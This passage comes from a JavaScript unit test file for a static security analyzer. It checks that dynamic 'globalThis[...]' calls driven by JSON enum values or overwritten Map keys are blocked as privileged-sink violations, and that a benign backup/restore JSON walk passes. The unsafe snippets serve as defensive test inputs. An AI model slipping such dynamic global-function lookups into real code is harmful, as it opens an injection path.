    'enums.json': JSON.stringify(flatLeafEnumObj),
    'index.js': "const E = require('./enums.json'); const tbl = { ko: 'div', en: 'span' }; document.createElement(tbl[E.LOC.KO]);",
  });
  assert.equal(
    largeEnumSafe.ok,
    true,
    `static enum with >64 flat leaf nodes must remain clean: ${JSON.stringify(largeEnumSafe.violations)}`
  );

  const deepContainerEnumObj = { LOC: { KO: 'ko', EN: 'en' } };
  for (let i = 0; i < 66; i += 1) {
    deepContainerEnumObj[`G${i}`] = { nested: { a: `v${i}a`, b: `v${i}b` } };
  }
  const largeEnumTruncatedKey = analyzeFiles({
    'enums.json': JSON.stringify(deepContainerEnumObj),
    'index.js': "const E = require('./enums.json'); globalThis[E.G65.nested.a]('1');",
  });
  assert.equal(
    largeEnumTruncatedKey.ok,
    false,
    'uncloned tail key in >64-container-node static JSON module must fail closed on privileged sink'
  );

  // 4. Benign Map.set/get(dynamicParam) -> unshift/slice/find -> JSON roundtrip -> Object.keys walk must pass without false FOLD_OVERFLOW
  const benignMapJsonWalk = analyzeProgram(`
    const store = new Map();
    function walk(val) {
      const stack = [val];
      while (stack.length > 0) {
        const cur = stack.pop();
        if (!cur || typeof cur !== 'object') continue;
        const keys = Object.keys(cur);
        for (let i = 0; i < keys.length; i += 1) {
          const k = keys[i];
          stack.push(cur[k]);
        }
      }
    }
    function writeScope(scopeId, rawJson) {
      const data = JSON.parse(rawJson);
      walk(data);
      const list = store.get(scopeId) || [];
      const serialized = JSON.stringify(data, null, 2);
      list.unshift({ fileName: 'b.bak', data: JSON.parse(serialized) });
      store.set(scopeId, list.slice(0, 10));
    }
    function restore(scopeId, opts) {
      const list = store.get(scopeId) || [];
      const chosen = opts && opts.fileName
        ? list.find((b) => b.fileName === opts.fileName)
        : list[0];
      if (chosen) writeScope(scopeId, JSON.stringify(chosen.data));
    }
    writeScope(globalThis.reqScope, globalThis.rawPayload);
    restore(globalThis.reqScope, globalThis.restoreOpts);
  `);
  assert.equal(
    benignMapJsonWalk.ok,
    true,
    `benign Map dynamic-key backup/restore -> JSON roundtrip -> Object.keys walk must pass: ${JSON.stringify(benignMapJsonWalk.violations)}`
  );

  const dynamicMapUnknownOverwrite = analyzeProgram(`
    const m = new Map();
    m.set('a', 'safe');
    m.set(globalThis.dynKey, globalThis.dynVal);
    globalThis[m.get('a')]('1');
  `);
  assert.equal(
    dynamicMapUnknownOverwrite.ok,
    false,
    'Map dynamic-key overwrite with unknown value must still block privileged globalThis lookup'
  );
});
